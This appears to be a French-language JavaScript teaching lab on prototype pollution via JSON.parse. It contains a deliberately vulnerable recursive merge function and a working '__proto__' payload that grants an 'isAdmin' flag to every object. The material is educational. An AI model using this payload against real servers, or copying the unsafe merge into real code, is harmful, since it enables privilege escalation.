//----------------------------------------------
// LAB07 : Pollution de Prototype via JSON.parse
//----------------------------------------------

// 1. : La différence fondamentale ---
console.log("--- 1. COMPARAISON CODE vs JSON ---");

// Cas A : Objet Littéral (Comportement spécial de JS)
const objetCode = {
  __proto__: { polluted: "Oui (via Code)" },
};

// Cas B : JSON Parse (Comportement "bête" du JSON)
// Simule une donnée reçue d'une API ou d'un Websocket
const jsonString = '{"__proto__": {"polluted": "Oui (via JSON)"}}';
const objetJSON = JSON.parse(jsonString);

console.log(
  "Objet Code possède la propriété '__proto__' ?",
  objetCode.hasOwnProperty("__proto__")
);
// -> FALSE. (Car JS l'a utilisée pour définir le parent, ce n'est plus une propriété accessible directement)

console.log(
  "Objet JSON possède la propriété '__proto__' ?",
  objetJSON.hasOwnProperty("__proto__")
);
// -> TRUE ! (C'est une propriété comme une autre. C'est le payload prêt à exploser)

// 2. : L'attaque (LE MERGE) ---
console.log("\n--- 2. L'EXPLOITATION ---");

// Une fonction merge vulnérable classique
const merge = (target, source) => {
  for (let key in source) {
    if (source[key] && typeof source[key] === "object") {
      if (!target[key]) target[key] = {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
};

// SCÉNARIO : Le serveur reçoit le JSON malveillant et le fusionne avec un objet vide
const userInput = JSON.parse('{"__proto__": {"isAdmin": true}}');
const userSession = {};

console.log("Avant pollution, isAdmin global ?", {}.isAdmin); // undefined

// Le moment critique :
// La fonction merge voit la clé "__proto__" dans l'objet JSON.
// Elle l'utilise pour accéder au prototype de 'userSession' (target['__proto__'])
// Et elle y écrit {isAdmin: true}
merge(userSession, userInput);

console.log("Fusion terminée.");

// 3. : La preuve ---
console.log("\n--- 3. VÉRIFICATION DES DÉGÂTS ---");

const innocentUser = {};
console.log("L'utilisateur innocent est-il Admin ?", innocentUser.isAdmin);

if (innocentUser.isAdmin) {
  console.log("SUCCESS : Le prototype global a été pollué via JSON !");
} else {
  console.log("Échec de la pollution.");
}
